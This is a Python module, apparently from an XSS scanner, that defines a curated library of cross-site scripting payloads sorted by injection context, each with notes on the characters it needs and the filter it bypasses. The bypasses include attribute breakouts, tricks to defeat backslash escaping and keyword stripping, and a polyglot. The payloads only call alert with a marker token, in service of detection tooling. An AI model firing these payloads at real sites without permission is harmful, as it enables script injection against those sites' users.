"""Structured payload library with provenance metadata.

Unlike the original flat *.txt lists, each payload declares the context(s) it
targets, the characters it REQUIRES to work, the technique, and a verification
marker slot ({MARK}). The engine uses `requires` against the character matrix
to drop payloads that cannot possibly fire in the observed context - this is
what prevents suggesting a <script> payload when < and > are HTML-encoded.

{MARK} is replaced with a unique token the browser verifier (later milestone)
watches for, so a confirmed execution is tied to this exact injection.
"""
from __future__ import annotations

from dataclasses import dataclass, field

from ..contexts import Context


@dataclass(frozen=True)
class PayloadDef:
    template: str                 # contains {MARK}
    contexts: tuple[Context, ...]
    requires: tuple[str, ...]     # chars that must survive literally
    technique: str
    note: str = ""

    def render(self, mark: str) -> str:
        return self.template.replace("{MARK}", mark)


# One curated, explainable set per context. Deliberately small and high-signal;
# the engine mutates/encodes as needed rather than relying on volume.
LIBRARY: list[PayloadDef] = [
    # --- HTML text ---
    PayloadDef("<svg onload=alert({MARK})>", (Context.HTML_TEXT, Context.HTML_COMMENT),
               ("<", ">"), "tag-injection", "SVG onload, no closing tag needed"),
    PayloadDef("<img src=x onerror=alert({MARK})>", (Context.HTML_TEXT, Context.HTML_COMMENT),
               ("<", ">"), "tag-injection", "classic img/onerror"),
    PayloadDef("<script>alert({MARK})</script>", (Context.HTML_TEXT,),
               ("<", ">", "/"), "script-tag", "only if raw script tags execute"),

    # --- double-quoted attribute ---
    PayloadDef('"><svg onload=alert({MARK})>', (Context.ATTR_DOUBLE,),
               ('"', "<", ">"), "attr-breakout", "close quote+tag, inject element"),
    PayloadDef('" autofocus onfocus=alert({MARK}) x="', (Context.ATTR_DOUBLE,),
               ('"',), "attr-event", "stay in tag, add event handler"),
    # slash separators dodge space-mangling filters; trailing // comments out the
    # element's own closing quote so the handler stays valid JS (no breakout needed)
    PayloadDef('"/autofocus/onfocus=alert({MARK})//', (Context.ATTR_DOUBLE,),
               ('"', "/"), "attr-event-slash",
               "slash-delimited handler, // eats the trailing quote"),
    # nested keyword: a filter that strips "autofocus" once (non-recursively)
    # turns autoautofocusfocus back into autofocus. Only fires where that strip
    # happens; elsewhere the plain autofocus payload above fires first.
    PayloadDef('" autoautofocusfocus onfocus=alert({MARK}) x="', (Context.ATTR_DOUBLE,),
               ('"',), "attr-event-nested", "defeat non-recursive autofocus stripping"),

    # --- single-quoted attribute ---
    PayloadDef("'><svg onload=alert({MARK})>", (Context.ATTR_SINGLE,),
               ("'", "<", ">"), "attr-breakout", ""),
    PayloadDef("' autofocus onfocus=alert({MARK}) x='", (Context.ATTR_SINGLE,),
               ("'",), "attr-event", ""),
    PayloadDef("'/autofocus/onfocus=alert({MARK})//", (Context.ATTR_SINGLE,),
               ("'", "/"), "attr-event-slash",
               "slash-delimited handler, // eats the trailing quote"),
    PayloadDef("' autoautofocusfocus onfocus=alert({MARK}) x='", (Context.ATTR_SINGLE,),
               ("'",), "attr-event-nested", "defeat non-recursive autofocus stripping"),

    # --- unquoted attribute ---
    PayloadDef(" autofocus onfocus=alert({MARK}) ", (Context.ATTR_UNQUOTED,),
               ("=",), "attr-event", "space-delimited event handler"),
    PayloadDef("><svg onload=alert({MARK})>", (Context.ATTR_UNQUOTED, Context.TAG_NAME, Context.ATTR_NAME),
               (">", "<"), "attr-breakout", ""),

    # --- JS string contexts ---
    PayloadDef('";alert({MARK});//', (Context.SCRIPT_STRING_DOUBLE,),
               ('"',), "js-string-break", "terminate string, new statement"),
    PayloadDef('"-alert({MARK})-"', (Context.SCRIPT_STRING_DOUBLE,),
               ('"',), "js-expr", "expression break, survives some filters"),
    PayloadDef("';alert({MARK});//", (Context.SCRIPT_STRING_SINGLE,),
               ("'",), "js-string-break", ""),
    PayloadDef("'-alert({MARK})-'", (Context.SCRIPT_STRING_SINGLE,),
               ("'",), "js-expr", ""),
    # backslash bypass: when the server escapes the delimiter (\") but leaves a
    # literal backslash, a leading \ consumes its escaping and the quote breaks out.
    # Two terminators: // for filters that leave slashes alone, and <!-- (a legacy
    # JS line comment) for filters that also escape '/' (// -> \/\/, which breaks //).
    PayloadDef('\\";alert({MARK})//', (Context.SCRIPT_STRING_DOUBLE,),
               ("\\", "/"), "js-backslash-break", "inject \\ to defeat \\\" escaping"),
    PayloadDef('\\";alert({MARK})<!--', (Context.SCRIPT_STRING_DOUBLE,),
               ("\\", "<"), "js-backslash-break", "slash-escaping variant (<!-- comment)"),
    PayloadDef("\\';alert({MARK})//", (Context.SCRIPT_STRING_SINGLE,),
               ("\\", "/"), "js-backslash-break", "inject \\ to defeat \\' escaping"),
    PayloadDef("\\';alert({MARK})<!--", (Context.SCRIPT_STRING_SINGLE,),
               ("\\", "<"), "js-backslash-break", "slash-escaping variant (<!-- comment)"),
    # JS object/block breakout + keyword-safe call. 8680439..toString(30) === "alert",
    # so this[8680439..toString(30)](x) calls alert(x) without the literal word
    # "alert" - beating filters that block the keyword. "}; / '}; also close an
    # enclosing object or block the value sits in.
    PayloadDef('"};this[8680439..toString(30)]({MARK});//', (Context.SCRIPT_STRING_DOUBLE,),
               ('"', "}"), "js-obj-break", "close string+block, keyword-safe alert"),
    PayloadDef('"};this[8680439..toString(30)]({MARK});{"', (Context.SCRIPT_STRING_DOUBLE,),
               ('"', "}", "{"), "js-obj-break", "balanced string+block breakout"),
    PayloadDef("'};this[8680439..toString(30)]({MARK});{'", (Context.SCRIPT_STRING_SINGLE,),
               ("'", "}", "{"), "js-obj-break", "balanced string+block breakout"),
    PayloadDef("';this[8680439..toString(30)]({MARK});//'", (Context.SCRIPT_STRING_SINGLE,),
               ("'",), "js-obj-break", "close string, keyword-safe alert"),

    PayloadDef("${alert({MARK})}", (Context.SCRIPT_TEMPLATE,),
               ("{", "}"), "template-literal", "interpolation inside backticks"),

    # --- raw script block ---
    PayloadDef("alert({MARK})", (Context.SCRIPT_BLOCK,),
               (), "js-inline", "already inside executable JS"),
    PayloadDef("</script><svg onload=alert({MARK})>", (Context.SCRIPT_BLOCK,),
               ("<", ">", "/"), "script-break", "escape the script element"),

    # --- event-handler attributes (on*): already-executing JS. Entities are
    # decoded before the JS engine runs, so a quote reflected as &#39; still
    # closes the string. Close the enclosing call, run alert, comment the rest. ---
    PayloadDef("');alert({MARK})//", (Context.EVENT_STRING_SINGLE,),
               ("'", ")", "/"), "event-handler-break",
               "close the single-quoted arg + call, then run alert (on* handler)"),
    PayloadDef("';alert({MARK});//", (Context.EVENT_STRING_SINGLE,),
               ("'", "/"), "event-handler-break",
               "close a single-quoted string in an on* handler"),
    PayloadDef('");alert({MARK})//', (Context.EVENT_STRING_DOUBLE,),
               ('"', ")", "/"), "event-handler-break",
               "close the double-quoted arg + call, then run alert (on* handler)"),
    PayloadDef('";alert({MARK});//', (Context.EVENT_STRING_DOUBLE,),
               ('"', "/"), "event-handler-break",
               "close a double-quoted string in an on* handler"),
    PayloadDef(";alert({MARK})//", (Context.EVENT_BLOCK,),
               ("(", ")"), "event-handler-inline",
               "bare JS in an on* handler: chain a new statement"),
    PayloadDef("alert({MARK})", (Context.EVENT_BLOCK,),
               ("(", ")"), "event-handler-inline",
               "bare JS in an on* handler is already executable"),

    # --- polyglot fallback (context could not be classified) ---
    PayloadDef("'\"></title></style></textarea><svg onload=alert({MARK})>",
               (Context.UNKNOWN, Context.HTML_TEXT), ("<", ">"), "polyglot",
               "closes common RCDATA/quote contexts, then injects an element"),
]
